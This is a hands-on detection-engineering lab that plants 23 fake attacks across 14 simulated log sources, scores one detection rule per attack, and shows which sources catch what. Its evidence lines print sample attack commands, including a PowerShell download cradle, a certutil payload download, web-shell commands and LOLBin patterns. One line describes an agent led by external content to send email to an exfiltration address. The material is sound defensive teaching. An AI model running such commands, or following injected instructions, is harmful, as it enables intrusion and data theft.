# Lab: 23 attacks, 14 log sources, one detection rule each

> **Cheat sheet:** [23 cyberattacks and their detection signals](../../03-attacks-and-detection-signals.md). This lab turns the infographic's three columns (threat, what to watch for, where to check) into running code.
> **Builds on (linked, not rebuilt):** [SIEM lab and Sigma-style rules](../../../cybersecurity-track/06-siem-sentinel-splunk/README.md) · [KQL and SPL cheat sheet](../../../cybersecurity-track/06-siem-sentinel-splunk/05-kql-spl-cheat-sheet.md) · [EDR alert investigation](../../../cybersecurity-track/07-edr-xdr-mdr/04-investigating-an-edr-alert.md) · [Cloud logging and detection](../../../cybersecurity-track/10-cloud-security/03-cloud-logging-and-detection.md) · [DNS log analyzer](../../../cybersecurity-track/02-networking/04-dns-dhcp-http-tls.md#41-the-lab-dns-log-analyzer) · [Database activity monitoring](../../../cybersecurity-track/11-database-security/03-activity-monitoring-and-siem.md) · [AI SOC and SOAR playbooks](../../../brightix-course/m06-ai-security-monitoring-and-soc/labs/ai-soar-playbooks/README.md) (what happens **after** an alert: enrichment, correlation, response)

**Time:** 60-90 minutes. **Tests:** 53, all offline. Standard library + `aisec_lab` only, deterministic. **Only test systems you own or have written permission to test.**

All data is **fake**: public IPs come from the documentation ranges 192.0.2.0/24, 198.51.100.0/24 and 203.0.113.0/24, ASNs from the documentation ASN ranges, domains end in `example.com` / `.net` / `.org` / `.example`, users are first names `@example.com`, CVE IDs are `CVE-2099-xxxx`, phone numbers are 555-01xx, and the AWS account is the documentation ID `111122223333`. A test enforces this.

![23 attacks: signal and log source](../../../images/cs-attacks-detection-signals.svg)

## Goal

1. Generate one day of logs for **14 log sources** (`make_fixtures.py` → `fixtures/*.jsonl`): benign noise, **tricky benign look-alikes**, and **23 planted attacks**, one per infographic row. `fixtures/ground_truth.json` records which events are planted, and only the scorer reads it, never the rules.
2. Run **one rule per attack** (`detectors.py`). Each rule implements the infographic's "what to watch for" signal and emits alerts with an **ATT&CK tag, severity, evidence and the sources it used**.
3. Score it: **detected?**, true positives, cross-scenario hits, **false positives on benign noise**, precision.
4. Answer the manager's question: **which log source would have caught it**, which sources to onboard first, and what you miss **with only IdP + EDR**.

## Concept

**DBA analogy.** Each log source is a table. A detection rule is a saved query with a `WHERE` (the signal), a `GROUP BY` (the entity: user, source IP, host, token), a `HAVING` (the threshold) and sometimes a join to a baseline table (last week's behaviour, like comparing today's AWR with a baseline snapshot). If the table was never loaded (the source was never onboarded), the query has nothing to run on. The "drop one source" table in the demo is a dependency report: which reports break if you drop this table?

**SOC analogy.** Precision is "how many of my alerts were real". Recall is "how many real attacks did I alert on". The lab measures both against ground truth, the way you test a rule with a true-positive sample and a benign sample before you ship it ([detection engineering: testing detections](../../../cybersecurity-track/06-siem-sentinel-splunk/02-detection-engineering.md#24-testing-detections)).

### The 14 log sources

| Key | File | Stands for | Rules that need it |
|---|---|---|---|
| `idp` | `idp_signins.jsonl` | Entra ID `SigninLogs` + `AuditLogs`, Okta System Log (Okta keeps both in one stream, like this file) | spray, stuffing, push bombing, session hijack, consent, spearphish, vishing |
| `edr` | `edr_process.jsonl` | Defender for Endpoint / CrowdStrike / Sysmon: process, file, registry and logon events | ClickFix, web shell, LOLBin, ransomware, lateral movement |
| `dns` | `dns.jsonl` | Resolver query logs, Zeek `dns.log` | DNS tunnelling |
| `netflow` | `netflow.jsonl` | Zeek `conn.log`, VPC Flow Logs, NDR | C2 beaconing |
| `waf` | `waf.jsonl` | WAF / CDN access logs | SQL injection, DDoS |
| `api` | `api_gateway.jsonl` | API gateway access logs | API token abuse |
| `cloud` | `cloud_audit.jsonl` | CloudTrail, Azure Activity | cloud misconfiguration |
| `edge` | `edge_appliance.jsonl` | VPN / firewall syslog | edge exploitation |
| `ci` | `ci.jsonl` | CI dependency-verification steps | supply chain |
| `agent` | `agent_tools.jsonl` | Agent / MCP gateway traces | indirect prompt injection |
| `helpdesk` | `helpdesk_calls.jsonl` | ITSM call and ticket records | vishing (optional: adds context) |
| `dlp` | `dlp.jsonl` | DLP / CASB | data exfiltration, insider (optional: raises severity) |
| `email` | `email_clicks.jsonl` | `UrlClickEvents`, Proofpoint TAP | spearphishing |
| `db` | `db_audit.jsonl` | Oracle Unified Audit + DAM row counts | insider threat |

`email_clicks` and `db_audit` are two sources beyond the infographic's list: "link clicks" and "DBA data access" need their own tables. Some sources hold **history days** (IdP 7 days, EDR logons 7, DLP and DB audit 14), because baselines need history.

### The rules (signal → logic)

| Attack | Rule logic (thresholds in `CONFIG`) |
|---|---|
| Password spraying | per source IP, 30-min window: ≥10 distinct users, ≤3 failures each, <30% "unknown user" |
| Credential stuffing | per ASN + user agent, 10 min: ≥30 password attempts, ≥30% unknown users; critical if any succeeded |
| MFA push bombing | per user: an approval preceded by ≥5 denied/timed-out pushes in 30 min |
| Session hijacking | same `session_id` later used with `auth=token` from a new IP **and** new ASN |
| OAuth consent abuse | consent to an unverified app with any high-risk scope; critical with `offline_access` |
| ClickFix | `explorer.exe` → PowerShell/mshta/cmd with a download cradle or `-enc`, **and** a matching `RunMRU` write within 2 min |
| Web shell | parent in {w3wp, httpd, nginx, java, php-cgi…}, child in {cmd, powershell, sh, whoami, net…} |
| LOLBin abuse | per-binary argument patterns (`certutil -urlcache`, `regsvr32 /i:http … scrobj.dll`, `mshta http`, `rundll32 javascript:`) |
| Ransomware | per host + process, 60 s: ≥30 renames that change the extension, ≥80% to one new extension (+ shadow-copy deletion in the evidence) |
| Lateral movement | admin logons today to (account, source, destination) pairs never seen in 7 days of history; ≥2 new destinations in 60 min |
| DNS tunnelling | per **base domain**: ≥50 unique subdomains, average longest label ≥25 characters, average Shannon entropy ≥3.5 bits/char; allow-list for known hash-lookup services |
| C2 beaconing | per (src, dst, port): ≥20 connections, mean gap 10 s to 1 h, **coefficient of variation ≤ 0.1**; allow-list for known agents |
| SQL injection | ≥3 requests from one source matching SQL **syntax** patterns (after URL-decoding) |
| API token abuse | a token seen from a new IP whose first 10 minutes reach ≥ max(5 × the token's median per 10 min, 50) calls |
| Data exfiltration | today's bytes to non-corporate destinations ≥ max(20 × the user's daily median, 200 MB) |
| Cloud misconfiguration | public-access-block removed, `Principal: "*"` without a condition, `0.0.0.0/0` on admin/DB ports (22, 3389, 1521…), public blob access |
| Edge exploitation | critical IPS signature on a device, then within 60 min an account creation or config change by an unknown actor or from outside the management subnet |
| DDoS | ≥3 consecutive minutes at ≥ max(10 × median req/min, 50) **and** ≥20% 5xx |
| Spearphishing | email click → interactive sign-in for that user from an ASN not in their history, within 30 min |
| Vishing | help-desk MFA-reset call → IdP MFA reset within 60 min → new-ASN device/sign-in within 2 h; critical if callback not verified; **medium "degraded" alert if help-desk data is missing** |
| Supply chain | `dependency_verify` with digest ≠ lockfile, signature ≠ valid, or an unknown builder |
| Indirect prompt injection | in one trace: an external `read`, then a `tool_call` not in `approved_plan`; critical for sink tools (send_email, http_post…) |
| Insider threat | DBA query/export ≥100k rows at an hour outside that DBA's 14-day baseline hours; critical if a DLP copy follows within 2 h |

Two pieces of signal maths are worth knowing by heart:

- **Shannon entropy** of a string = −Σ p(c) · log2 p(c) over its characters. `aaaa` = 0, `abab` = 1, `abcd` = 2, 16 equally used hex digits = 4 bits/char. The planted base32 labels score about 4.46. Short readable names score much lower.
- **Coefficient of variation** of the gaps between connections = standard deviation ÷ mean. Gaps of 60, 60, 60 → 0. Gaps of 50 and 70 → 10/60 = 0.167. The planted beacon (60 s ± 3 s) → 0.03. The chat keep-alive (10 to 50 s) → about 0.4.

## Steps

1. **Run the demo** (below) and read section 2. Every planted attack is found, and there is **one** false positive.
2. **Read the false positive.** `it.ops2` is a new admin on day one, logging on to two servers for the first time. It is the classic lateral-movement false positive. Fix it in the data model, not by muting the rule: join HR joiner data or change tickets. Or try `run_all(ds, config={"lateral_min_new_dsts": 3})`: the false positive disappears and the attack (3 hosts) is still caught. A tighter threshold always buys precision with recall. Here it was cheap, but next time the attacker may touch only two hosts.
3. **Read the cross-scenario hit.** The DLP exfiltration rule also fired on the **insider's** USB copy. That is not noise: two independent rules caught one incident. Correlate them into one case (see the [SOAR lab](../../../brightix-course/m06-ai-security-monitoring-and-soc/labs/ai-soar-playbooks/README.md)).
4. **Look at what the allow-lists hide** (section 4). The antivirus hash lookups look exactly like DNS tunnelling, and the monitoring agent beacons more regularly than the malware (CV 0). An allow-list is a decision: keep it short, reviewed and visible.
5. **Break the AND in ClickFix.** Delete the registry events from the EDR data: `D.r_clickfix(dict(ds, edr=[e for e in ds["edr"] if e["event_type"] != "registry"]), D.CONFIG)` returns nothing. With the process signal alone you would also alert on every admin who pastes a one-liner, so decide which you want.
6. **Evade the beacon rule.** In `make_fixtures.gen_netflow`, change the jitter from `uniform(-3, 3)` to `uniform(-25, 25)` (about 40%), re-run `make_fixtures.py`, then run the demo. C2 beaconing is now **missed**, which is why the cheat sheet tells you to also look at byte regularity, rare destinations and TLS fingerprints. (Then put it back, or the fixture test fails as a reminder.)
7. **Read sections 6 and 7.** Without the IdP you lose 7 detections, and with IdP + EDR alone you keep 11 of 23. Write a one-paragraph log-onboarding proposal from these numbers.

## Run

```text
.venv/Scripts/python cheat-sheets/labs/detection-signals/make_fixtures.py     # optional: regenerate fixtures
.venv/Scripts/python cheat-sheets/labs/detection-signals/demo.py
.venv/Scripts/python -m pytest cheat-sheets/labs/detection-signals -q -p no:cacheprovider
```

## Real demo output

```text
== 1. Fourteen fake log sources (one day, 2026-11-03 UTC; some with history days) ==
  source       file                   events  planted  real-world example
  IdP          idp_signins.jsonl         893       77  Entra ID SigninLogs/AuditLogs, Okta System Log
  EDR          edr_process.jsonl         521      132  Defender for Endpoint, CrowdStrike, Sysmon + 4624
  DNS          dns.jsonl                 830      150  Windows DNS analytic log, Infoblox, Route 53 Resolver, Zeek dns.log
  NDR/flow     netflow.jsonl            1196      180  Zeek conn.log, VPC Flow Logs, NDR
  WAF          waf.jsonl                1038      567  AWS WAF, Azure Front Door, Cloudflare, F5
  API gw       api_gateway.jsonl        1471      400  Apigee, Kong, AWS API Gateway, APIM
  Cloud audit  cloud_audit.jsonl         157        3  CloudTrail, Azure Activity Log, GCP Audit Logs
  Edge appl.   edge_appliance.jsonl      151        4  IPS, admin, config, account events
  CI           ci.jsonl                  112        1  dependency and provenance verification steps
  Agent logs   agent_tools.jsonl          94        3  agent gateway / MCP gateway logs
  Help desk    helpdesk_calls.jsonl       12        1  ITSM
  DLP          dlp.jsonl                 206        7  Purview, Netskope, endpoint DLP
  Email clicks email_clicks.jsonl         31        1  Defender for Office 365 UrlClickEvents, Proofpoint TAP
  DB audit     db_audit.jsonl            318        2  Oracle Unified Audit + a DAM tool for row counts
  total: 7030 events, 23 planted attack scenarios

== 2. Scorecard: one rule per attack, all sources onboarded ==
  group             attack                     needs               found alerts  TP  X  FP  prec  severity ATT&CK (verify)
  Identity & access Password spraying          IdP                 yes        1   1  0   0  100%  high     T1110.003
  Identity & access Credential stuffing        IdP                 yes        1   1  0   0  100%  critical T1110.004
  Identity & access MFA push bombing           IdP                 yes        1   1  0   0  100%  high     T1621
  Identity & access Session hijacking          IdP                 yes        1   1  0   0  100%  high     T1539, T1550.004, T1557
  Identity & access OAuth consent abuse        IdP                 yes        1   1  0   0  100%  critical T1528, T1550.001
  Endpoint & server ClickFix                   EDR                 yes        1   1  0   0  100%  high     T1204.004, T1059.001
  Endpoint & server Web shell                  EDR                 yes        2   2  0   0  100%  high     T1505.003
  Endpoint & server LOLBin abuse               EDR                 yes        2   2  0   0  100%  high     T1218, T1105
  Endpoint & server Ransomware                 EDR                 yes        1   1  0   0  100%  critical T1486, T1490
  Network           Lateral movement           EDR                 yes        2   1  0   1   50%  high     T1021, T1078
  Network           DNS tunnelling             DNS                 yes        1   1  0   0  100%  high     T1071.004, T1048, T1572
  Network           C2 beaconing               NDR/flow            yes        1   1  0   0  100%  high     T1071.001, T1573
  Cloud, web & API  SQL injection              WAF                 yes        1   1  0   0  100%  high     T1190
  Cloud, web & API  API token abuse            API gw              yes        1   1  0   0  100%  critical T1550.001, T1528
  Cloud, web & API  Data exfiltration          DLP                 yes        2   1  1   0  100%  high     T1567.002, T1052.001
  Cloud, web & API  Cloud misconfiguration     Cloud audit         yes        3   3  0   0  100%  high     T1530, T1562.007
  Cloud, web & API  Edge exploitation          Edge appl.          yes        1   1  0   0  100%  critical T1190, T1136, T1098
  Cloud, web & API  DDoS                       WAF                 yes        1   1  0   0  100%  high     T1498, T1499.002
  Other high-impact Spearphishing              Email clicks + IdP  yes        1   1  0   0  100%  high     T1566.002, T1557, T1078.004
  Other high-impact Vishing                    Help desk + IdP     yes        1   1  0   0  100%  critical T1566.004, T1656, T1098.005
  Other high-impact Supply-chain attack        CI                  yes        1   1  0   0  100%  critical T1195.002, T1195.001
  Other high-impact Indirect prompt injection  Agent logs          yes        1   1  0   0  100%  critical ATLAS AML.T0051.001
  Other high-impact Insider threat             DB audit + DLP      yes        1   1  0   0  100%  critical T1213, T1005, T1052.001
  detected 23/23 planted attacks | 29 alerts | 27 TP, 1 cross-scenario (X), 1 false positive(s)

== 3. One line of evidence per attack (what the analyst sees first) ==
  [high    ] Password spraying          203.0.113.50 failed against 14 accounts in 26 min, at most 1 attempt(s) per account
  [critical] Credential stuffing        48 password attempts, 73% unknown users, 3 IPs, successes: ['wen@example.com', 'zane@example.com']
  [high    ] MFA push bombing           7 denied/timed-out pushes, then approved at 16:15 UTC from 203.0.113.81
  [high    ] Session hijacking          session sid-0545 began at 192.0.2.10 (AS64500) and was replayed from 203.0.113.120 (AS64511, XE) with no re-auth
  [critical] OAuth consent abuse        consented to unverified app 'PDF Converter Pro' with Files.ReadWrite.All, Mail.Read + offline_access
  [high    ] ClickFix                   kofi pasted a command into Win+R: powershell -w hidden -nop -c "iex (iwr -useb https://verify-human.exam...
  [high    ] Web shell                  w3wp.exe spawned 2 shell(s): cmd.exe /c whoami; cmd.exe /c net user
  [high    ] LOLBin abuse               certutil.exe: certutil.exe -urlcache -split -f http://203.0.113.33/a.png C:\Users\Public\a.exe
  [critical] Ransomware                 C:\ProgramData\syshelper.exe renamed 120 files to '.lockd' after deleting shadow copies
  [high    ] Lateral movement           svc_backup logged on from WS-007 to 3 hosts it never used before: DC01, SRV-FS01, SRV-SQL01
  [high    ] DNS tunnelling             150 unique subdomains, avg longest label 48 chars, entropy 4.46 bits/char, top client 10.20.1.23 (150 queries, 1 client(s))
  [high    ] C2 beaconing               180 connections, every 60s, CV 0.030, avg 320 B out
  [high    ] SQL injection              7 requests with SQL payloads, 3 returned 5xx (the app may be passing input to the DB)
  [critical] API token abuse            tok_partner_billing used from new IP 203.0.113.150 (AS64510): 400 calls in 10 min vs baseline 5
  [high    ] Data exfiltration          3240 MB to ['drive.personal-storage.example'] vs daily median 37 MB
  [high    ] Cloud misconfiguration     deploy-temp: S3 Block Public Access removed
  [critical] Edge exploitation          'CVE-2099-0417 auth bypass attempt (fake CVE)' from 203.0.113.99 then admin_account_created, config_change, admin_login withi
  [high    ] DDoS                       8 minutes at up to 73 req/min (baseline 2), 49% 5xx, 131 sources
  [high    ] Spearphishing              clicked https://sso-portal.example.net/session/verify (sender payroll-notice.example.org), then signed in from 203.0.113.140 
  [critical] Vishing                    call call-201 from +1-555-0142 (callback verified: False) -> MFA reset by hd.agent3@example.com -> sign-in from AS64511
  [critical] Supply-chain attack        fastjsonx==3.2.0: digest != lockfile; signature invalid; untrusted builder
  [critical] Indirect prompt injection  read external content (vendor-invoices.example.org), then called off-plan tool 'send_email' -> drop@exfil-mail.example
  [critical] Insider threat             1,450,000 rows from ['HR.EMPLOYEES', 'SCHEMA:CUSTOMER'] at 02:13 UTC (baseline hours 8-18); then copy to USB: SanDisk (remova

== 4. Noise: false positives, cross-scenario hits, allow-listed look-alikes ==
  FALSE POSITIVE  lateral_movement   it.ops2 logged on from WS-019 to 2 hosts it never used before: SRV-APP02, SRV-WEB01
  CROSS-SCENARIO  data_exfiltration  2114 MB to ['USB: SanDisk (removable)', 'partner.example.org'] vs daily median 39 MB
  ALLOW-LISTED    dns_tunnelling     avlookup.example would alert without the allow-list
  ALLOW-LISTED    c2_beaconing       10.20.1.11 -> 198.51.100.10:443 would alert without the allow-list
  ALLOW-LISTED    c2_beaconing       10.20.1.12 -> 198.51.100.10:443 would alert without the allow-list
  ALLOW-LISTED    c2_beaconing       10.20.1.13 -> 198.51.100.10:443 would alert without the allow-list
  tricky benign that did NOT alert: office-NAT password-expiry burst (6 users), one slow MFA approve,
    Wi-Fi->mobile IP change (same ASN), traveller with fresh MFA, verified-app consent, certutil -hashfile,
    w3wp->csc.exe, backup agent writing 150 files, chat keep-alive (CV ~0.4), flash sale (no 5xx),
    O'Brien / 'select a plan' / 'union station' searches, partner API IP change at normal rate,
    month-end report surge from a known IP, 1.5 GB video to SharePoint, verified MFA reset,
    org-only bucket policy, 0.0.0.0/0 on 443, routine VPN config change, nightly expdp job, daytime 150k-row query

== 5. Which log source would have caught it ==
  attack                     this lab needs        optional    also visible in (real life)
  Password spraying          IdP                   -           VPN/edge auth logs, on-prem AD 4625/4771, Okta ThreatInsight
  Credential stuffing        IdP                   -           WAF/CDN bot management on /login, API gateway auth endpoints
  MFA push bombing           IdP                   -           Authenticator app logs, help-desk calls about 'random prompts'
  Session hijacking          IdP                   -           CASB / M365 audit (MailItemsAccessed), app logs with session IDs
  OAuth consent abuse        IdP                   -           Defender for Cloud Apps / app governance, M365 unified audit log
  ClickFix                   EDR                   -           Proxy/DNS (the cradle URL), email/web gateway (the lure page)
  Web shell                  EDR                   -           WAF (POSTs to new .aspx/.jsp files), file-integrity monitoring on web roots
  LOLBin abuse               EDR                   -           Proxy/DNS (the download), AppLocker/WDAC logs
  Ransomware                 EDR                   -           File-server audit (4663), backup alerts, canary files, SMB volume in NDR
  Lateral movement           EDR                   -           Windows Security 4624 type 3/10 in the SIEM, NDR (SMB/RDP/WinRM east-west)
  DNS tunnelling             DNS                   -           EDR DNS events (Sysmon 22), Zeek dns.log in NDR, firewall DNS inspection
  C2 beaconing               NDR/flow              -           Proxy logs, EDR network events (Sysmon 3), DNS (periodic lookups)
  SQL injection              WAF                   -           App/DB error logs (ORA-00933/ORA-01756 spikes), DAM, RASP
  API token abuse            API gw                -           Secrets-scanning alerts (the leak), WAF, cloud audit for the token's identity
  Data exfiltration          DLP                   -           CASB/proxy upload volume, NDR egress bytes, cloud storage audit
  Cloud misconfiguration     Cloud audit           -           CSPM findings (posture, not the change event), IaC scan in CI
  Edge exploitation          Edge appl.            -           NDR (odd traffic from the appliance), vendor integrity-check tool, EDR if supported
  DDoS                       WAF                   -           CDN/load-balancer metrics, NetFlow volume, upstream provider alerts
  Spearphishing              Email clicks + IdP    -           Proxy/DNS (the lure domain), mailbox audit (new inbox rules)
  Vishing                    IdP                   Help desk   Telephony/IVR logs, ITSM ticket notes
  Supply-chain attack        CI                    -           Registry audit logs, SBOM diff, EDR on build runners
  Indirect prompt injection  Agent logs            -           MCP/agent gateway egress logs, DLP on the sink (mail, HTTP)
  Insider threat             DB audit              DLP         UEBA over DB audit + DLP + HR signals, PAM session recordings

== 6. Onboarding priority: drop ONE source, count the detections you lose ==
  without IdP           lose  7: Password spraying, Credential stuffing, MFA push bombing, Session hijacking, OAuth consent abuse, Spearphishing, Vishing
  without EDR           lose  5: ClickFix, Web shell, LOLBin abuse, Ransomware, Lateral movement
  without WAF           lose  2: SQL injection, DDoS
  without Agent logs    lose  1: Indirect prompt injection
  without API gw        lose  1: API token abuse
  without CI            lose  1: Supply-chain attack
  without Cloud audit   lose  1: Cloud misconfiguration
  without DB audit      lose  1: Insider threat
  without DLP           lose  1: Data exfiltration; weaker: Insider threat
  without DNS           lose  1: DNS tunnelling
  without Edge appl.    lose  1: Edge exploitation
  without Email clicks  lose  1: Spearphishing
  without NDR/flow      lose  1: C2 beaconing
  without Help desk     lose  0: weaker: Vishing

== 7. 'If you only had IdP + EDR logs' ==
  detected 11/23 (all sources: 23/23)
    kept    Password spraying
    kept    Credential stuffing
    kept    MFA push bombing
    kept    Session hijacking
    kept    OAuth consent abuse
    kept    ClickFix
    kept    Web shell
    kept    LOLBin abuse
    kept    Ransomware
    kept    Lateral movement
    kept    Vishing (degraded: severity medium, no call record)
    MISSED  DNS tunnelling              needs DNS
    MISSED  C2 beaconing                needs NDR/flow
    MISSED  SQL injection               needs WAF
    MISSED  API token abuse             needs API gw
    MISSED  Data exfiltration           needs DLP
    MISSED  Cloud misconfiguration      needs Cloud audit
    MISSED  Edge exploitation           needs Edge appl.
    MISSED  DDoS                        needs WAF
    MISSED  Spearphishing               needs Email clicks
    MISSED  Supply-chain attack         needs CI
    MISSED  Indirect prompt injection   needs Agent logs
    MISSED  Insider threat              needs DB audit
  Note: a real EDR also records DNS queries and network connections (Sysmon 22/3, DeviceNetworkEvents),
  so in real life IdP + EDR partly covers DNS tunnelling and beaconing. This lab keeps those in their own sources.
```

How to read it:

- **Section 2:** 23/23 detected, 29 alerts: 27 true positives, 1 cross-scenario hit and 1 false positive. Precision is 100% for every rule except lateral movement (50%). Some attacks give more than one alert (two web shells on two servers, two LOLBins, three cloud changes). In a real SIEM you would group them into one incident.
- **Sections 6 and 7:** the IdP is worth 7 detections and EDR 5, while every other source is worth 1 or 2. Most of those 1-detection sources still matter, though, because they cover the attacks that hurt most (edge devices, supply chain, insider). Coverage is not only a count.
- **Degraded, not lost:** without help-desk data, vishing is still caught from the IdP chain (reset → new device → new ASN) but only as **medium**. Without DLP, the insider alert drops from critical to high.
- **The note under section 7** matters in interviews: in real life EDR also sees DNS and network connections, so IdP + EDR covers a bit more than this lab shows. The lab keeps sources separate on purpose, so each dependency is easy to see.

## Run it in your SIEM (hedged)

The rules translate directly to KQL and SPL. The [cheat sheet](../../03-attacks-and-detection-signals.md) has a sketch for most rows, and the [KQL and SPL cheat sheet](../../../cybersecurity-track/06-siem-sentinel-splunk/05-kql-spl-cheat-sheet.md) has the everyday queries. Table and field names below are the common ones; **adapt them to your tables and verify** with `| take 5` / `| head 5`.

```kusto
// C2 beaconing: coefficient of variation of connection gaps (Defender XDR / Sentinel)
DeviceNetworkEvents
| where Timestamp > ago(1d) and RemoteIPType == "Public"
| sort by DeviceName asc, RemoteIP asc, RemotePort asc, Timestamp asc
| extend Gap = iff(DeviceName == prev(DeviceName) and RemoteIP == prev(RemoteIP) and RemotePort == prev(RemotePort),
                   datetime_diff("second", Timestamp, prev(Timestamp)), long(null))
| where isnotnull(Gap)
| summarize N = count(), MeanGap = avg(Gap), SdGap = stdev(Gap) by DeviceName, RemoteIP, RemotePort
| where N >= 20 and MeanGap between (10 .. 3600)
| extend CV = SdGap / MeanGap
| where CV <= 0.1
```

Splunk (SPL), MFA push bombing on Okta (event names: verify in your System Log):

```text
index=okta eventType IN ("user.mfa.okta_verify.deny_push","user.authentication.auth_via_mfa")
| eval denied=if(eventType=="user.mfa.okta_verify.deny_push",1,0)
| stats sum(denied) as denies max(eval(if(denied=0,_time,null()))) as approved_at by actor.alternateId
| where denies>=5 AND isnotnull(approved_at)
```

Then do what this lab does, in the SIEM:

1. **Replay a true positive.** Run the attack safely in a **test tenant or lab VM you own** (for example Atomic Red Team tests for ClickFix-like PowerShell or LOLBins on a throwaway VM), and confirm the rule fires.
2. **Run it on 30 days of real data** before you enable it, and count false positives. Tune with allow-lists and baselines, not by raising thresholds until it goes quiet.
3. **Write the false-positive notes and the first triage step** into the rule (Sigma `falsepositives:`, Sentinel analytics rule description), as in the [Sigma-style rules](../../../cybersecurity-track/06-siem-sentinel-splunk/lab/rules/password_spray.yml) of the SIEM lab.
4. **Map coverage** with ATT&CK IDs (verify them at attack.mitre.org) and keep a "which source feeds which rule" table, as section 5 of the demo does.

## Files

| File | What it does |
|---|---|
| `make_fixtures.py` | Deterministic generator for the 14 JSONL files and `ground_truth.json` (seed 20261103) |
| `detectors.py` | `CONFIG`, 23 rules (`RULES`), helpers (`shannon_entropy`, `coefficient_of_variation`, `base_domain`), `run_all`, `classify`, `scorecard`, `suppressed` |
| `demo.py` | Scorecard, evidence, noise, coverage, "drop one source", "IdP + EDR only" |
| `test_cs_detection_signals.py` | 53 tests: fixtures are fake and deterministic, 23/23 detected, exactly 1 known false positive, entropy and CV maths, beacon and DNS rules on hand-made data, removing a source removes exactly its dependent detections |

## What you learned

- Every infographic row is a **query over a specific table**. If you never onboard the table, the attack is invisible, whatever your SIEM costs.
- **Behaviour beats indicators:** the rules key on parent-child pairs, rates, baselines and sequences, not on the attacker's IPs (which change).
- **Sequences** (click → sign-in, call → reset → new device, exploit → new admin, read external → off-plan tool) are stronger than single events, and they are why the SIEM sits in the "where to check" column.
- **Tricky benign data is the real test.** Office NAT bursts, mobile IP changes, nightly expdp jobs and antivirus DNS lookups are what break naive rules.
- **Baselines per entity** (per user, per token, per DBA) beat global thresholds.

## Interview questions

<details><summary><b>Q1. Your manager can fund two more log sources. How do you decide which?</b></summary>
Build a coverage map: for each attack or ATT&CK technique you care about, which source shows it. Then rank sources by what they add over what you already have, weighted by impact and cost. In this lab, IdP and EDR together cover 11 of 23 attacks. The next sources depend on the business: internet-facing apps → WAF; cloud-heavy → cloud audit (cheap); VPN appliances → edge syslog (no EDR on them); crown-jewel databases → DB audit + DLP. I would show the "drop one source" table and the gaps by name, not only a count.
</details>

<details><summary><b>Q2. How does your DNS-tunnelling rule avoid alerting on every CDN?</b></summary>
It needs three things together, per base domain: volume (many unique subdomains), length (long labels) and randomness (Shannon entropy around 3.5 bits/char or more). CDNs have long names, but few unique ones per client. Antivirus hash lookups match all three, so they go on an explicit, reviewed allow-list, and the lab prints what the allow-list hides. In production I would add record type (TXT/NULL), bytes per domain and domain age, and use the Public Suffix List for the base domain.
</details>

<details><summary><b>Q3. Explain the coefficient of variation in beacon detection, and its limits.</b></summary>
Take the gaps between a host's connections to one destination. CV is their standard deviation divided by their mean, so it does not depend on the period. A 60-second beacon with ±3 s jitter gives about 0.03, and human traffic gives about 1. The limits: C2 frameworks add 20 to 50% jitter or sleep for hours, legitimate agents are perfectly periodic (allow-list them), and NAT can merge hosts. Combine CV with payload-size regularity, destination rarity and age, and JA3/JA4, and look over long windows.
</details>

<details><summary><b>Q4. Your lateral-movement rule fires on a new IT admin. Do you raise the threshold?</b></summary>
Not first. The alert is technically correct (new admin paths), and the missing context is that the person is new. Enrich with HR joiner data, change tickets and asset ownership, and suppress known onboarding for a short window. Raising the threshold from 2 to 3 new hosts removed the false positive here and still caught the attack, but only because this attacker touched three hosts. Any threshold change should be tested against true-positive samples, and the trade-off written down.
</details>

---

Only test systems you own or have written permission to test.
